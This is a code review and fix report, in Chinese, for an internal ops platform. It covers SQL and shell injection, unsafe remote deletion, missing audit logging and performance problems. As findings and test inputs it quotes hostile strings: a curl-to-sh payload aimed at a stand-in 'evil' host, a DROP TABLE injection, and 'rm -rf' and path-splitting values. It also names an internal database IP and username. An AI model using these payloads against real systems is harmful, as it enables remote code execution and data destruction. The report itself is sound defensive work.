# xhm2 运维平台代码审查报告

- 审查日期：2026-11-13
- 审查范围：`common/`（45 个 Python 文件，约 1.05 万行）、`modules/` 全部业务模块、`ansible/` playbook、`framework.yaml`、`menus/`、`xhm/` 入口、`bin/`、`requirements.txt`（合计约 2.6 万行）
- 审查方式：人工逐文件审查 + 针对性 grep 交叉验证，严重项已逐一抽查代码确认

---

## 一、总体评分：58 / 100（C 级，需整改后方可视为生产就绪）

### 评分标准（百分制，按维度加权）

| 维度 | 权重 | 评分要点 |
|------|------|----------|
| 安全性 | 40 分 | 凭据管理、注入防护（SQL/命令）、危险操作确认与白名单、审计覆盖、传输加密 |
| 性能 | 25 分 | 算法复杂度、N+1/重复 IO、资源泄漏、阻塞与超时控制、并发模型 |
| 可靠性/正确性 | 20 分 | 错误处理、竞态与原子性、边界条件、功能是否真实可用 |
| 可维护性 | 15 分 | 一致性、配置集中化、依赖管理、死代码/文档漂移 |

### 扣分规则

- 严重问题：每项 -10（从对应维度扣，扣完为止）
- 高：每项 -5；中：每项 -2；低：每项 -0.5
- 已有良好实践（见第五节）每项酌情加分，封顶至该维度上限

### 各维度得分

| 维度 | 得分 | 主要扣分项 |
|------|------|-----------|
| 安全性 | 15 / 40 | 严重 ×3（明文口令残留、远程 rm 分词注入、yuan 版 SQL 注入）+ 高 ×7（default('all')、target_jars 注入、无审计、批量 stop 无确认、rsync 未引用、charset 探测注入、archive 删除源） |
| 性能 | 17 / 25 | 中 ×4（gonghao 全量日志拉取、check_nginx N+1 SSH、code_quality 重复 AST 解析、inventory_monitoring 串行 SSH） |
| 可靠性 | 14 / 20 | 高 ×2（beifen_rollback glob 失效、包模式导入崩溃）+ 中 ×2（_runtime.json 竞态、包装层超时 300s 与配置 600s 不一致） |
| 可维护性 | 12 / 15 | 中 ×1（run_ansible 与 manage_jar.yml 参数不匹配）+ 低若干（依赖未锁定、死代码、文档漂移） |

**值得肯定**：平台整体硬化水平高于一般内部工具——无 pickle/yaml.load/eval、凭据全部走环境变量或 login-path、SQL 经 stdin 下发、输出路径白名单 fail-closed、SSH accept-new、临时文件 0600 + 原子写、del_redis/manage_service 有确认门。下面的问题集中在少数残留模块和新链路的"漏网之鱼"。

---

## 二、问题清单（按严重程度排序）

### 严重（3 项）

#### S1. 明文数据库口令残留在工作区文件
- **位置**：`modules/sql/yuan/config.py_ceshi:8-11`
- **代码**：`MYSQL_PASSWORD = "<明文已轮换，现改为环境变量 / --login-path 注入>"`（含 `MYSQL_HOST = "10.108.228.233"`、`MYSQL_USER = "yxhsh_xhm_rw"`）
- **触发原因**：手工测试残留文件；`.gitignore` 的 `*_ceshi` 规则使其未入库，但明文口令仍躺在磁盘上。
- **后果**：任何能读到该目录的场景（整机打包、备份、误用 `git add -f`、共享目录）都会泄露疑似生产 GoldenDB 口令。
- **修复**：立即删除该文件并**轮换该口令**；将残留文件扫描纳入 `common/code_quality.py` 静态检查。

#### S2. 远程 `rm -rf` 白名单含空格，未加引号拼接 → 任意远程文件删除
- **位置**：`common/base_exec.py:17-22, 140-144`
- **代码**：`_REMOTE_GLOB_ALLOWED` 包含空格和 `/`；`rm_cmd = "rm %s%s%s" % (..., remote_path)` 无引号拼接。
- **触发原因**：`remote_path="/tmp/x /etc"` 中所有字符都在白名单内，通过校验后被 shell 分词成两个目标。
- **后果**：单个畸形路径即以 SSH 用户身份在所有目标主机递归强删任意目录（`/etc`、`/app`）。
- **修复**：从白名单中移除空格；目录部分要求 shell-safe、basename 单独允许 glob 字符；改用 `find -name '<quoted>' -delete`。

#### S3. `modules/sql/yuan/queryAndUpdate_sql.py`：SQL 注入 + 失败掩盖 + 口令上命令行（主线的加固全部缺失）
- **位置**：`modules/sql/yuan/queryAndUpdate_sql.py:76, 78, 90-92, 101-110, 126-138`
- **触发原因**：这是主线 `queryAndUpdate_sql.py` 加固前的陈旧副本：
  - a) `sql_quote` 只双写单引号不转义反斜杠，MySQL 默认模式下 `\'` 提前闭合字面量，可注入任意 SQL 进多语句 `UPDATE ...; COMMIT; SELECT ...`；
  - b) `--force` 使 UPDATE 失败被后续 SELECT 掩盖为成功；
  - c) `--password=` 明文上 argv，本机任意用户 `ps` 可见。
- **后果**：任意 SQL 执行、失败写入误报成功、凭据泄露。
- **修复**：直接删除 `yuan/` 副本或同步主线修复（`validate_paramvalue` 禁止 `\ ' " ; -- # /* */`、去掉 `--force`、改用 login-path）。

### 高（7 项）

#### H1. `mysql_charset.py:106-113` 字符集探测 SQL 注入（绕过 `validate_sql_safety`）
- **触发原因**：探测路径在 `build_mysql_cmd()` 的 `_safe_positional()` 校验**之前**执行，`database` 字段直接 `.format` 进 SQL 字符串并经 stdin 多语句执行。
- **后果**：任务配置中 `database = "x'; DROP TABLE t; -- "` 即以探测连接凭据执行任意 SQL。
- **修复**：用 `_DB_IDENT_PATTERN` 校验后再拼接，拒绝含 `'` 的库名。

#### H2. `remote_command.yml:39,57-64` / `remote_clean.yml:49,109-112`：删除/任意命令 playbook 目标默认 `all`
- **触发原因**：`hosts: "{{ target | default('all') }}"`；clean 仅有 `forbidden_keyword: "log"` 一道防线，无路径白名单；非交互环境自动 `confirm=true`（`xhm/remote_cmd.py:197-201`）。
- **后果**：漏写 target 或路径笔误（`clean_path=/projects`）即在约 70 台主机上并发执行且失败无感知（`failed_when: false`）。
- **修复**：target 必填（缺失即 assert 失败）；增加清理目录前缀白名单（仅 `/tmp`、`/app/update` 等）；`confirm=true` 仅允许与白名单目录组合。

#### H3. `tasks/start.yml:29,98` / `tasks/stop.yml:18,71`：`target_jars` 拼入 bash 双引号字符串，命令注入面
- **触发原因**：`check_list="{{ target_jars | join(' ') }}"` 进入 bash 双引号，`$()`、反引号、`"` 闭合均有效；入口 `run_ansible.py:224-225` 对用户输入零过滤。
- **后果**：jar 名输入 `x"$(curl evil|sh)"` 即在所有目标主机以 wasadmin 执行任意命令。与 `remote_clean.yml` 已修复的 P1-③ 同类，但 jar 链路未覆盖。
- **修复**：入口对 jar 名做 `^[A-Za-z0-9._-]+$` 白名单校验，或改用 `$1` 位置参数传值。

#### H4. `remote_archive.yml:66-72`：`remove_source=true` 打包后递归删源，无确认无校验
- **触发原因**：`remote_cmd.py:161-165` 将任意 `k=v` 透传进 extra_vars，archive 链路不走 `validate_clean_args`。
- **后果**：`xhm remote archive jara1 /logs/hsh /tmp/x.tar.gz remove_source=true` 打包后直接递归删除日志目录，绕过框架自承诺的拦截。
- **修复**：`remove_source=true` 时强制走 `validate_clean_args` + 确认流程。

#### H5. `xhm remote` 全链路（cmd/clean/cfg/copy/archive）无审计日志
- **位置**：`xhm/remote_cmd.py` 全文无 `log_audit` 调用；对照 `common/audit.py:6-12` 自述"远程操作无审计是合规红线"，`manage_service.py:104-110` 已正确接入。
- **后果**：最高危的任意命令/文件清理通道恰好是审计盲区，事后无法追溯。
- **修复**：`_run_playbook` 前后统一 `log_audit(sub, target, 脱敏 extra_vars, rc)`。

#### H6. `run_ansible.py:286-298,352-355`：批量 `stop` 无确认门
- **触发原因**：`batch_mode=True` 跳过唯一确认（`input("回车执行...")`）；`manage_service.py:187-190` 的 `--yes` 强制校验未同步到此链路。
- **后果**：一条 CLI 命令即可停掉整个集群的 JAR 服务，无人工检查点，违反平台 P0-3 策略。
- **修复**：批量 stop 强制 `--yes`，空 target_alias 执行前拒绝。

#### H7. rsync/scp 远程目标路径未加引号
- **位置**：`common/parallel_utils.py:130-131, 272-274`、`common/ssh_utils.py:214`、`common/push.py:281, 300-303`
- **触发原因**：rsync/scp 的远程侧由远程 shell 解析，`dest_path` 等操作员输入无引用无校验（同文件 SSH 路径已正确使用 `shlex.quote`，此处不一致）。
- **后果**：目标路径含 `;`、`$()`、空格即在所有远程主机执行命令或拆分目标。
- **修复**：`"{}@{}:{}".format(user, host, shlex.quote(dest_path))`。

### 中（8 项）

| # | 位置 | 问题 | 后果 | 修复 |
|---|------|------|------|------|
| M1 | `beifen_rollback.py:28-31` | `shlex.quote("*.jar_2*")` 抑制远程 glob，`_list_backups` 恒返回空 | **JAR 回滚功能实质失效**，`--list`/恢复均报"无可用备份" | 只引用目录；`timestamp_val` 校验 `^[0-9]{8,14}$` 后拼接未引用模式 |
| M2 | `beifen_rollback.py:125` | 裸名 `from beifen_deploy import ...` 在包模式下不可解析 | `xhm beifen --rollback` 在文档推荐的包模式下直接崩溃 | 改用本包通用的 `lazy_module("beifen_deploy")` |
| M3 | `check_nacos/config.py:15` + `check_nacos.py:204-209` | Nacos 登录默认走 http 明文 | 用户名/口令/token 内网可嗅探 | 默认 https；http 需显式 opt-in |
| M4 | `gonghao.py:22-45, 465` | 每台主机 `cat` 整个远端日志过 SSH，本地再过滤，串行处理 | 日志量增长 → SSH 传输与内存线性膨胀，撑爆 cron 窗口 | 过滤下沉远端（awk 按时间字段）+ 主机并行 |
| M5 | `task_scheduler.py:72-80` + `execute_sql.py:381-382,426-431` | 并行任务对 `_runtime.json` 无锁读改写、原地写入 | 状态丢失/文件损坏 → cron 节奏失效，任务提前重跑 | threading.Lock + tmp 文件 + `os.replace` |
| M6 | `dml_safety.py:29-47,128-155` | 风险分级漏掉 GRANT/REVOKE/CREATE USER/CALL/SET PASSWORD | 提权语句被归为 LOW，跳过确认直接执行 | 扩展模式，或改为语句类型白名单 |
| M7 | `manage_service.py:103` / `run_ansible.py:281` | 包装层硬编码 timeout=300 与 `framework.yaml` 的 `playbook_timeout: 600` 不一致 | 慢主机场景中途杀 playbook，服务停在半启动态 | 统一读配置 |
| M8 | `remote_config.yml:59-118` | `config_path` 任意路径可改，无白名单 | 可写 `~/.ssh/authorized_keys`、`~/.bashrc` 等持久化通道（配合 H5 无审计更危险） | 路径前缀白名单，禁 `~/.ssh`、`~/.bashrc`、`/etc` |

### 低（代表性 8 项，完整清单见附录）

| # | 位置 | 问题 | 修复 |
|---|------|------|------|
| L1 | `common/monitoring.py:274,311-319`、`common/profiler.py:79,105` | `_alerts`/`_history` 无界增长（兄弟结构已用 deque(maxlen)） | 统一 `deque(maxlen=N)` |
| L2 | `common/utils.py:443-487` | `run_command_streaming` 无超时、未注册子进程 | 加超时看门狗 + `register_proc` |
| L3 | `common/profiler.py:91`、`common/monitoring.py:247` | `cpu_percent(interval=1)` 每次采集阻塞 1 秒 | `interval=None` 非阻塞 |
| L4 | `common/inventory_utils.py:411-417` | `is_valid_ip` 接受 `" 1"`、`"010"` 等畸形段 | 用 `ipaddress.IPv4Address` |
| L5 | `common/inventory_parser.py:47-64` | `jara[1:999999]` 范围展开无上界 | 上限 10k + 明确报错 |
| L6 | `.gitignore:37-40` | 缺 `*.pem`/`*.key`/`.env*`/`id_rsa*`/`.mylogin.cnf` 等兜底规则 | 补规则 + CI 加 gitleaks |
| L7 | `requirements.txt` | 依赖只有下限无锁定/哈希 | 锁定版本 + hashes |
| L8 | `del_redis.py:250-257` | `REDISCLI_AUTH=<明文>` 经 `sh -c` 出现在远端 `ps` | stdin/here-doc 传递或远端 0700 临时脚本 |

---

## 三、性能瓶颈专题汇总

1. **N+1 SSH**：`check_nginx.py:66-77`（每主机 `1+2×端口数` 次 SSH）、`inventory_monitoring.py:277-285`（串行逐端口）——`batch_probe_host` 已在 process_monitor 落地，应推广。
2. **全量数据搬运**：`gonghao.py` 每 10 分钟全量拉远端日志本地过滤（M4）；`performance.py:298-301` `read_lines` 一次性读全文件，违背"流式"设计。
3. **重复计算**：`code_quality.py` 同一文件 AST 解析约 9-10 次、每个 import 节点重建全树父映射 → O(k×N)。
4. **阻塞操作**：`cpu_percent(interval=1)` 串行采集循环中每秒阻塞；`run_command_streaming` 无超时；ansible 包装层无 `async/poll`。
5. **资源泄漏**：`monitoring._alerts`、`profiler._history`、`_errors`（类属性被实例遮蔽）无界增长；`run_command_streaming` 子进程不进注册表，SIGINT 后成孤儿。

## 四、安全风险专题汇总

1. **注入类**：SQL 注入 2 处（S3 yuan 副本、H1 charset 探测）；命令注入 3 处（S2 rm 分词、H3 target_jars、H7 rsync 路径）。
2. **敏感信息**：明文口令文件（S1）、口令上 argv（S3c）、口令走 http（M3）、DES 本地可逆解密（`framework.yaml:181`）。
3. **权限/确认控制**：default('all')（H2）、批量 stop 无确认（H6）、archive 删源无校验（H4）、DML 风险分级漏提权语句（M6）。
4. **审计缺失**：xhm remote 全链路无审计（H5）；`audit.py:43-52` 操作人身份可被 `LOGNAME=root` 伪造。

## 五、已核查无问题的项（简要）

- 全仓库无 `pickle` / `yaml.load` / `eval` / `os.system`；YAML 全部 `safe_load`。
- `execute_sql` 链路：输出路径白名单 fail-closed、SQL 经 stdin、mysqldump 选项白名单 + 硬拒绝。
- `del_redis`/`manage_service`：确认门 + `shell_quote` + 口令指纹日志（无明文）。
- SSH：`accept-new` 主机密钥策略、BatchMode、ControlPath 不在 /tmp、无 sudo/become 滥用。
- 临时文件随机名 0600 + 原子 `os.replace`；锁文件有 PID 复用检测。

---

## 附录：整改优先级建议

| 阶段 | 内容 |
|------|------|
| 立即（24h） | S1 删文件 + 轮换口令；S3 删除/替换 yuan 副本；S2 白名单去空格 |
| 本周 | H1-H7：playbook target 必填、jar 名白名单、rsync 引用、批量 stop --yes、remote 链路审计 |
| 两周内 | M1-M8：回滚功能修复、_runtime.json 加锁、超时统一、config_path 白名单 |
| 持续 | L 级 + 依赖锁定 + gitleaks 进 CI + `code_quality.py` 增加口令/残留文件规则 |

---

# 第二部分：修复记录（2026-11-13）

26 项问题全部落地修改。验证方式：全部改动文件 `py_compile` 通过；`python -m unittest` 75 项中仅 7 项失败，均为**改动前既有**的 Windows 环境问题（`~/.xhm/locks` 权限、GBK 控制台导致 CLI 子进程断言失败），与本次修改无关；关键拦截逻辑已用定向脚本逐条验证。

## 严重

| 编号 | 修改文件 | 修复内容 | 验证结果 |
|------|----------|----------|----------|
| S1 | `modules/sql/yuan/config.py_ceshi` | 已删除（明文口令文件） | 文件不存在；**口令仍需人工轮换** |
| S2 | `common/base_exec.py` | 白名单移除空格、拒绝 `..` 上跳、`rm --` 终止选项解析；本地 glob 改为 `glob.glob` 展开 + argv 执行（不再 `shell=True`） | `'/tmp/x /etc'`、`'/tmp/../../etc'`、`'-rf'` 均被拒；`/tmp/*.log` 通过 |
| S3 | `modules/sql/yuan/queryAndUpdate_sql.py` | `sql_quote` 转义反斜杠、新增 `validate_paramvalue`、去掉 `--force`、口令改走 `MYSQL_PWD` 环境变量 | 与主线加固口径一致 |

## 高危

| 编号 | 修改文件 | 修复内容 | 验证结果 |
|------|----------|----------|----------|
| H1 | `common/mysql_charset.py` | `database` 先过 `_DB_IDENT_PATTERN` 再拼 SQL；空 `login_path` 不再拼 `--login-path=` | 非法库名直接跳过探测并告警 |
| H2 | `remote_command.yml`、`remote_clean.yml` | 新增目标校验（必须 `target=` 或 `-l`）；clean 增加路径白名单 `clean_allow_prefixes` + 系统目录黑名单 + 绝对路径/`..` 校验；`remote_command` 增加 `strict_rc` | YAML 解析通过；`/etc`、`/projects` 顶层、相对路径均被拦 |
| H3 | `tasks/start.yml`、`tasks/stop.yml`、`run_ansible.py` | playbook 侧 `target_jars` 正则白名单 assert；Python 侧 `_validate_jars` 入口拦截 | `x"$(id)`、`a b.jar`、`x;rm -rf /` 均抛 ValidationError |
| H4 | `remote_archive.yml`、`xhm/remote_cmd.py` | `remove_source=true` 时校验 src（clean 规则 + 系统目录黑名单 + 绝对路径）、强制 `--yes`/交互确认；playbook 增加前置 assert 与 pause | `/etc`、`/projects`、`relative/x`、`/projects/../etc` 全部拒绝；`/tmp/x` 放行 |
| H5 | `xhm/remote_cmd.py` | 新增 `_audit_remote`，六个子命令统一写 `log_audit`（敏感键脱敏） | 审计通道已接入 `_run_playbook` 前后 |
| H6 | `run_ansible.py` | 批量 `stop` 必须 `--yes`；target 解析为空直接拒绝 | 无 `--yes` 抛 ValidationError，带 `--yes` 正常进入执行 |
| H7 | `ssh_utils.py`、`parallel_utils.py` | scp 远程路径、rsync 拉取/分发路径统一 `shlex.quote` | 编译通过，与同文件既有 SSH 引用方式一致 |

## 中危

| 编号 | 修改文件 | 修复内容 |
|------|----------|----------|
| M1 | `beifen_rollback.py` | 只引用目录，glob 模式不引用（并校验时间戳 `^[0-9]{8,14}$`）→ 远端命令变为 `ls -1 /projects/mpass/*.jar_2*`，备份可正常列出 |
| M2 | `beifen_rollback.py` | 裸名 `from beifen_deploy import ...` 改为模块级 `lazy_module("beifen_deploy")`，包模式可用 |
| M3 | `check_nacos/config.py`、`check_nacos.py` | 默认 scheme 改 `https`；http 时打印明文告警；curl 回退改用 `urlencode` + 0600 临时文件 + `-d @file`（修复口令含 `&`/`=` 时登录失败）；`NACOS_PASS` 改为实时读取 |
| M4 | `gonghao.py` | 时间窗口下推远端 `awk` 过滤（只回传命中行），本地复核；主机采集改 `ThreadPoolExecutor` 并行 |
| M5 | `task_scheduler.py` | `_STATE_LOCK` 保护读改写；`_save_state` 改临时文件 + `os.replace` 原子写、权限 0600 | 8 线程×20 次并发后状态文件 8 条完整、无残留临时文件 |
| M6 | `dml_safety.py` | GRANT/REVOKE/CREATE USER/SET PASSWORD 判 HIGH，CALL 判 MEDIUM，并纳入 DDL（隐式提交）集合 | `GRANT`/`CREATE USER`/`SET PASSWORD` → HIGH；`CALL` → MEDIUM；`SELECT` → LOW |
| M7 | `manage_service.py`、`run_ansible.py`、`remote_cmd.py` | 三处硬编码 300s 统一改为 `defaults.playbook_timeout`（默认 600） |
| M8 | `remote_config.yml` | `config_path` 增加白名单前缀 + 拒绝 `.ssh`/`.bashrc`/`.profile`/`.netrc` 等 + 绝对路径/`..` 校验 |

## 低危

| 编号 | 修改文件 | 修复内容 |
|------|----------|----------|
| L1 | `monitoring.py`、`profiler.py` | `_alerts`、`SystemProfiler._history`、`NetworkProfiler._history` 改 `deque(maxlen=N)` |
| L2 | `utils.py` | `run_command_streaming` 增加 `timeout`（超时返回 124）、`register_proc`/`unregister_proc`，不再产生孤儿进程 |
| L3 | `profiler.py`、`monitoring.py` | `cpu_percent(interval=1)` → `interval=None`，采集不再阻塞 1 秒 |
| L4 | `inventory_utils.py` | `is_valid_ip` 要求 ASCII 规范十进制、无前导零 | `010.0.0.1`/` 1.2.3.4`/`999.1.1.1` → False |
| L5 | `inventory_parser.py`、`inventory_utils.py` | 范围展开上限 10000，超限抛错 |
| L6 | `.gitignore` | 补 `*.pem`/`*.key`/`.env*`/`id_rsa*`/`.mylogin.cnf`/`.ssh/` 等兜底规则 |
| L7 | `requirements.txt` | `PyYAML>=6.0.1,<7.0` |
| L8 | `del_redis.py`、`utils.py`、`ssh_utils.py` | 命令体经 stdin 交给远端 `sh -s` 执行（新增 `stdin_data` 透传），口令不再出现在远端 `ps` | 已验证 stdin 传递生效 |

## 附带修复（报告专题中提及）

- `common/audit.py`：操作人改为 `pwd.getpwuid(os.getuid())`，`LOGNAME=root` 无法再伪造身份。
- `common/error_handler.py`：`os.makedirs("")` 崩溃（`report.txt` 裸文件名场景）。
- `modules/monitor/check_nginx/check_nginx.py`、`common/inventory_monitoring.py`：改用 `batch_probe_host`，每主机 1 次 SSH（原 1+2×端口数），失败时回退逐项探测。
- `common/code_quality.py`：AST 与父指针表按文件缓存，消除同一文件被解析 9~10 次与 O(k×N) 父映射重建（全量检查 1.1s）。
- `common/ansible_ops.py`：`XHM_VERBOSE=1` 回显时脱敏 `config_line`/`config_block` 及敏感键。

## 仍需人工跟进

1. **轮换 S1 中的数据库口令**（口令已轮换，不再记录明文），代码层只能删文件。
2. **Nacos 迁移到 https**：`framework.yaml` 仍显式配置 `scheme: http`，现在会打印告警，需运维评估后切换。
3. **生产验证**：本次改动含 4 个 playbook，Windows 环境无法 `ansible-playbook --syntax-check`，建议在控制机执行：
   `ansible-playbook --syntax-check remote_command.yml remote_clean.yml remote_config.yml remote_archive.yml manage_jar.yml`
   并跑一次 `xhm remote clean --help` / 小范围主机灰度。
4. `requirements.txt` 已锁定区间，如需完全可复现建议补 `pip-compile` 生成的 lock 文件。

